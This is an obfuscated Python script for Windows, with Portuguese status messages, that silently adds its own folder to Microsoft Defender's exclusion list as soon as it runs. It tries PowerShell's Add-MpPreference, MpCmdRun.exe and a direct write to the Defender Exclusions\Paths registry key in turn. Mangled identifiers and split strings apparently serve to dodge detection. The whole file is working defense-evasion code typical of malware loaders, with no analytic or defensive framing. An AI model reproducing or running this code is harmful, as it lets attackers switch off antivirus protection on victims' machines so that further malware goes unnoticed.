import os #line:1
import sys #line:2
import subprocess #line:3
import winreg #line:4
SOFTWAREhnjuih7wyeruwybywbhyrbhywbr ='SOFTWARE'#line:5
Defenderhyuy7uwurwrhewr ='Defender'#line:6
Exclusions187yuh4j24yghyu2gubh3u4nj24bnjyu2j3 ='Exclusions'#line:7
ExclusionPath1323424324234232wdwdfsdfssd ='ExclusionPath'#line:8
exclusissssss ='addexclusion'#line:9
easdasdaMpPreference ='MpPreference'#line:10
def find_executable (O00OO00OO000O000O ):#line:11
    try :#line:12
        O0OO00O0O0O0OOOO0 =subprocess .check_output (['where',O00OO00OO000O000O ],shell =True ,stderr =subprocess .PIPE ,text =True )#line:13
        return O0OO00O0O0O0OOOO0 .strip ()#line:14
    except subprocess .CalledProcessError :#line:15
        return None #line:16
def add_exclusion_path (O00OO00OOO0OO0O0O ):#line:18
    OOO00000OO0000O00 =find_executable ('powershell.exe')#line:19
    OOO00OOO0O00O0000 =find_executable ('cmd.exe')#line:21
    OOO0O0OOOOOO00OOO ="MpCmdRun.exe"#line:23
    OOOO0OOOOOO0OOOOO =[]#line:25
    if OOO00000OO0000O00 :#line:27
        OOOO0OOOOOO0OOOOO .append (("PowerShell",f'"{OOO00000OO0000O00}" Add-{easdasdaMpPreference} -{ExclusionPath1323424324234232wdwdfsdfssd} "{O00OO00OOO0OO0O0O}"'))#line:28
    if OOO00OOO0O00O0000 :#line:31
        OOOO0OOOOOO0OOOOO .append (("CMD",f'cmd /c "{OOO0O0OOOOOO00OOO}" -{exclusissssss} -path "{O00OO00OOO0OO0O0O}"'))#line:32
    OOOO0OOOOOO0OOOOO .append (("Registry",f'{O00OO00OOO0OO0O0O}'))#line:34
    for OO0O0000OOOO0000O ,O0OO00OOOO000OOOO in OOOO0OOOOOO0OOOOO :#line:36
        try :#line:37
            if OO0O0000OOOO0000O =="Registry":#line:38
                add_registry_exclusion (O00OO00OOO0OO0O0O )#line:39
            else :#line:40
                subprocess .run (O0OO00OOOO000OOOO ,shell =True ,check =True )#line:41
            print (f"[!] Exclusão adicionada com sucesso usando {OO0O0000OOOO0000O}: {O00OO00OOO0OO0O0O}")#line:42
            return #line:43
        except Exception as OOOO0000000O0OOOO :#line:44
            print (f"Erro ao adicionar exclusão usando {OO0O0000OOOO0000O}: {OOOO0000000O0OOOO}")#line:45
    print ("[!] Nenhum método de exclusão foi bem-sucedido.")#line:47
def add_registry_exclusion (OO000000O00000000 ):#line:49
    try :#line:50
        O00O0OO0OO0OOOO0O =winreg .OpenKey (winreg .HKEY_LOCAL_MACHINE ,fr"{SOFTWAREhnjuih7wyeruwybywbhyrbhywbr}\Microsoft\Windows {Defenderhyuy7uwurwrhewr}\{Exclusions187yuh4j24yghyu2gubh3u4nj24bnjyu2j3}\Paths",0 ,winreg .KEY_ALL_ACCESS )#line:51
        winreg .SetValueEx (O00O0OO0OO0OOOO0O ,os .path .basename (OO000000O00000000 ),0 ,winreg .REG_SZ ,OO000000O00000000 )#line:52
        winreg .CloseKey (O00O0OO0OO0OOOO0O )#line:53
    except Exception as OO0000OO0O0O00000 :#line:54
        print (f"[!] Erro ao adicionar exclusão usando Registry: {OO0000OO0O0O00000}")#line:55
p23yuh4bj2g4242t42y64t72g42tu3625yg4yu2342gt42fg34fr2g3t4yhu23gt4y2ug4tv2f3tr256gvf3tyu3h4njb2yvgnjhyu34i928u42g =os .path .dirname (os .path .abspath (sys .argv [0 ]))#line:57
add_exclusion_path (p23yuh4bj2g4242t42y64t72g42tu3625yg4yu2342gt42fg34fr2g3t4yhu23gt4y2ug4tv2f3tr256gvf3tyu3h4njb2yvgnjhyu34i928u42g )#line:58
